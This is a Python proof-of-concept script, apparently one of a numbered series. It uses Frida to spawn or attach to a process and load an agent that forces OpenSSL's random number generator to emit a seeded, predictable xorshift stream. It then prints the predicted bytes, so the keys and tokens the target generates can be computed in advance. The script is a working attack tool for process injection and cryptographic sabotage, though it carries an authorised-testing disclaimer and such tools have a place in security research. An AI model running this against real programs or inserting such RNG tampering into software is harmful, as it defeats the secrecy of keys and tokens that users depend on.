#!/usr/bin/env python3
"""PoC 04: weak randomness.

Runs a program (or attaches to one) with agent.js loaded, which forces
OpenSSL's random number generator to produce a deterministic stream from a
seeded PRNG. Keys and tokens the program draws then repeat on every run and
can be computed in advance.

    predict.py [--seed N] -- PROGRAM [ARGS...]
    predict.py [--seed N] --bytes 32   # just print the predicted stream
    predict.py [--seed N] -p PID

Use it only on programs you own or are authorised to test.
"""
from __future__ import annotations

import argparse
import sys
import threading
from pathlib import Path

import frida

AGENT = Path(__file__).with_name("agent.js")


class Xorshift32:
    """The same PRNG as agent.js, so its output can be reproduced here."""

    def __init__(self, seed: int):
        self.state = (seed & 0xFFFFFFFF) or 1

    def byte(self) -> int:
        s = self.state
        s = (s ^ (s << 13)) & 0xFFFFFFFF
        s = (s ^ (s >> 17)) & 0xFFFFFFFF
        s = (s ^ (s << 5)) & 0xFFFFFFFF
        self.state = s
        return s & 0xFF

    def hex(self, n: int) -> str:
        return bytes(self.byte() for _ in range(n)).hex()


def parse_args() -> argparse.Namespace:
    parser = argparse.ArgumentParser(
        description="Force OpenSSL's RNG to a predictable stream and show the result.",
        usage="%(prog)s [--seed N] (--bytes N | -p PID | -- PROGRAM [ARGS...])")
    parser.add_argument("--seed", type=int, default=1337, help="PRNG seed (default 1337)")
    parser.add_argument("--bytes", type=int, metavar="N",
                        help="just print the first N bytes of the stream and exit")
    parser.add_argument("-p", "--pid", type=int, help="attach to a running process instead of starting one")
    parser.add_argument("command", nargs=argparse.REMAINDER, help="program to run, after --")
    args = parser.parse_args()
    if args.command and args.command[0] == "--":
        args.command = args.command[1:]
    if args.bytes is None and bool(args.pid) == bool(args.command):
        parser.error("give --bytes N, -p PID, or a program to run after --")
    return args


def run_target(args: argparse.Namespace) -> int:
    forced = 0
    finished = threading.Event()

    def on_message(message, _data):
        nonlocal forced
        if message["type"] == "error":
            print(f"agent error: {message.get('description')}", file=sys.stderr)
            if message.get("stack"):
                print(message["stack"], file=sys.stderr)
            return
        payload = message["payload"]
        if "forced" in payload:
            forced += payload["forced"]

    device = frida.get_local_device()
    pid = args.pid or device.spawn(args.command)
    session = device.attach(pid)
    session.on("detached", lambda *_: finished.set())

    script = session.create_script(AGENT.read_text(encoding="utf-8"))
    script.on("message", on_message)
    script.load()
    script.exports_sync.configure({"seed": args.seed})
    if not args.pid:
        device.resume(pid)

    try:
        finished.wait()
    except KeyboardInterrupt:
        session.detach()

    # The first bytes the program drew are the start of the stream, which we
    # can reproduce without having seen them.
    predicted = Xorshift32(args.seed).hex(32)
    print(f"[predict] seed {args.seed}: the first 32 forced bytes are {predicted}", file=sys.stderr)
    print(f"[predict] forced {forced} random byte(s)", file=sys.stderr)
    return 0 if forced else 1


def main() -> int:
    args = parse_args()
    if args.bytes is not None:
        print(Xorshift32(args.seed).hex(args.bytes))
        return 0
    return run_target(args)


if __name__ == "__main__":
    sys.exit(main())
